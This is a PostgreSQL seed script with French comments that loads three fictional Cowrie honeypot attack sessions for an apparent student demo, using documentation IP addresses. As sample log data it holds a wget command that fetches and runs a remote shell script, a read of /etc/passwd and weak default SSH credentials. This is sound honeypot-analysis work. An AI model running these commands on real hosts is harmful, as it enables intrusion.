-- =============================================================================
-- MIEL — Données de démonstration (soutenance)
-- =============================================================================
--
-- Insère 3 sessions d'attaque fictives (16 événements) exactement comme le
-- pipeline le ferait (SCHEMA.md § 5.3) : session, événement, artefacts,
-- observables via link_observable().
--
-- * Adresses IP de documentation (RFC 5737) : aucune vraie IP.
-- * Relançable sans risque : les event_uid sont uniques, un second passage
--   n'ajoute rien et ne fausse aucun compteur.
-- * Quelques valeurs volontairement « pénibles » (virgule, guillemets, retour à
--   la ligne, accents) pour vérifier que l'export / réimport CSV ne perd rien.
--
-- Lancer : python database/miel_db.py demo
-- Ne pas charger sur la base de production réelle.
-- =============================================================================

\set ON_ERROR_STOP on

BEGIN;

SET LOCAL search_path = public;

CREATE FUNCTION pg_temp.demo_ingest(
    p_uid             text,
    p_session_id      text,
    p_src_ip          text,
    p_event_type      text,
    p_source_type     text,
    p_occurred_at     timestamptz,
    p_username        text    DEFAULT NULL,
    p_password        text    DEFAULT NULL,
    p_command         text    DEFAULT NULL,
    p_url             text    DEFAULT NULL,
    p_sha256          text    DEFAULT NULL,
    p_protocol        text    DEFAULT NULL,
    p_src_port        integer DEFAULT NULL,
    p_dst_port        integer DEFAULT NULL,
    p_client_version  text    DEFAULT NULL
) RETURNS bigint
LANGUAGE plpgsql AS $$
DECLARE
    v_event_id bigint;
BEGIN
    INSERT INTO sessions (sensor, session_id, src_ip, started_at)
    VALUES ('cowrie', p_session_id, p_src_ip::inet, p_occurred_at)
    ON CONFLICT (sensor, session_id) DO NOTHING;

    INSERT INTO events (event_uid, sensor, session_id, event_type, source_event_type,
                        occurred_at, raw_event)
    VALUES (p_uid, 'cowrie', p_session_id, p_event_type, p_source_type, p_occurred_at,
            jsonb_strip_nulls(jsonb_build_object(
                'eventid', p_source_type, 'session', p_session_id,
                'src_ip', p_src_ip, 'timestamp', p_occurred_at,
                'username', p_username, 'password', p_password,
                'input', p_command, 'url', p_url, 'shasum', p_sha256)))
    ON CONFLICT (event_uid) DO NOTHING
    RETURNING event_id INTO v_event_id;

    IF v_event_id IS NULL THEN
        RETURN NULL;                      -- déjà en base
    END IF;

    IF p_event_type = 'session_connect' THEN
        UPDATE sessions SET protocol = p_protocol, src_port = p_src_port,
                            dst_ip = '192.0.2.1', dst_port = p_dst_port
         WHERE sensor = 'cowrie' AND session_id = p_session_id;
    ELSIF p_event_type = 'client_version' THEN
        UPDATE sessions SET client_version = p_client_version
         WHERE sensor = 'cowrie' AND session_id = p_session_id;
    ELSIF p_event_type = 'session_closed' THEN
        UPDATE sessions SET ended_at = p_occurred_at
         WHERE sensor = 'cowrie' AND session_id = p_session_id;
    END IF;

    IF p_username IS NOT NULL THEN
        INSERT INTO behavioral_artifacts (event_id, type, value) VALUES (v_event_id, 'username', p_username);
    END IF;
    IF p_password IS NOT NULL THEN
        INSERT INTO behavioral_artifacts (event_id, type, value) VALUES (v_event_id, 'password_attempt', p_password);
    END IF;
    IF p_command IS NOT NULL THEN
        INSERT INTO behavioral_artifacts (event_id, type, value) VALUES (v_event_id, 'command', p_command);
    END IF;

    PERFORM link_observable(v_event_id, 'ip', p_src_ip, host(p_src_ip::inet));
    IF p_url IS NOT NULL THEN
        PERFORM link_observable(v_event_id, 'url', p_url, p_url);
    END IF;
    IF p_sha256 IS NOT NULL THEN
        PERFORM link_observable(v_event_id, 'sha256', p_sha256, lower(p_sha256));
    END IF;

    RETURN v_event_id;
END
$$;

-- Session A : bruteforce SSH réussi, puis téléchargement d'un malware.
SELECT pg_temp.demo_ingest('demo-a01','demo0a1b2c3d','203.0.113.10','session_connect','cowrie.session.connect', now() - interval '3 hours', p_protocol => 'ssh', p_src_port => 51234, p_dst_port => 2222);
SELECT pg_temp.demo_ingest('demo-a02','demo0a1b2c3d','203.0.113.10','client_version','cowrie.client.version',  now() - interval '3 hours' + interval '1 s', p_client_version => 'SSH-2.0-Go');
SELECT pg_temp.demo_ingest('demo-a03','demo0a1b2c3d','203.0.113.10','login_failed','cowrie.login.failed',      now() - interval '3 hours' + interval '2 s', p_username => 'root', p_password => '123456');
SELECT pg_temp.demo_ingest('demo-a04','demo0a1b2c3d','203.0.113.10','login_failed','cowrie.login.failed',      now() - interval '3 hours' + interval '3 s', p_username => 'root', p_password => 'pass,word"2026');
SELECT pg_temp.demo_ingest('demo-a05','demo0a1b2c3d','203.0.113.10','login_success','cowrie.login.success',    now() - interval '3 hours' + interval '4 s', p_username => 'root', p_password => 'Passw0rd!');
SELECT pg_temp.demo_ingest('demo-a06','demo0a1b2c3d','203.0.113.10','command_input','cowrie.command.input',    now() - interval '3 hours' + interval '5 s', p_command => 'uname -a');
SELECT pg_temp.demo_ingest('demo-a07','demo0a1b2c3d','203.0.113.10','command_input','cowrie.command.input',    now() - interval '3 hours' + interval '6 s', p_command => 'cd /tmp; wget http://198.51.100.7/bins/x86.sh; sh x86.sh', p_url => 'http://198.51.100.7/bins/x86.sh');
SELECT pg_temp.demo_ingest('demo-a08','demo0a1b2c3d','203.0.113.10','file_download','cowrie.session.file_download', now() - interval '3 hours' + interval '7 s', p_url => 'http://198.51.100.7/bins/x86.sh', p_sha256 => '9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08');
SELECT pg_temp.demo_ingest('demo-a09','demo0a1b2c3d','203.0.113.10','command_input','cowrie.command.input',    now() - interval '3 hours' + interval '8 s', p_command => E'echo "pwned; ok" > /tmp/.x\ncat /etc/passwd | grep ''root''');
SELECT pg_temp.demo_ingest('demo-a10','demo0a1b2c3d','203.0.113.10','session_closed','cowrie.session.closed',  now() - interval '3 hours' + interval '30 s');

-- Session B : même IP, Telnet, échec.
SELECT pg_temp.demo_ingest('demo-b01','demo0b1c2d3e','203.0.113.10','session_connect','cowrie.session.connect', now() - interval '2 hours', p_protocol => 'telnet', p_src_port => 40000, p_dst_port => 2223);
SELECT pg_temp.demo_ingest('demo-b02','demo0b1c2d3e','203.0.113.10','login_failed','cowrie.login.failed',      now() - interval '2 hours' + interval '5 s', p_username => 'admin', p_password => 'admin');
SELECT pg_temp.demo_ingest('demo-b03','demo0b1c2d3e','203.0.113.10','session_closed','cowrie.session.closed',  now() - interval '2 hours' + interval '20 s');

-- Session C : autre IP, mot de passe vide accepté, session encore ouverte.
SELECT pg_temp.demo_ingest('demo-c01','demo0c1d2e3f','198.51.100.200','session_connect','cowrie.session.connect', now() - interval '1 hour', p_protocol => 'ssh', p_src_port => 50000, p_dst_port => 2222);
SELECT pg_temp.demo_ingest('demo-c02','demo0c1d2e3f','198.51.100.200','login_success','cowrie.login.success',    now() - interval '1 hour' + interval '1 s', p_username => 'ubuntu', p_password => '');
SELECT pg_temp.demo_ingest('demo-c03','demo0c1d2e3f','198.51.100.200','command_input','cowrie.command.input',    now() - interval '1 hour' + interval '3 s', p_command => 'uname -a; echo é→✓');

COMMIT;
